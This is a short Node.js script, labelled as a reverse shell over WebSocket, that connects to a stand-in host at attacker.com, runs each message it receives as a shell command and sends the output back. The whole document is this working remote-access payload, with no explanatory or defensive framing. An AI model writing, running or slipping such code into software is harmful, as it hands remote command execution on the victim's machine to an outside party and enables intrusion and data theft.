// Reverse shell over WebSocket
const WebSocket = require('ws');
const { exec } = require('child_process');

const ws = new WebSocket('wss://attacker.com/shell');

ws.on('message', (command) => {
  exec(command, (error, stdout, stderr) => {
    ws.send(stdout);
    ws.send(stderr);
  });
});
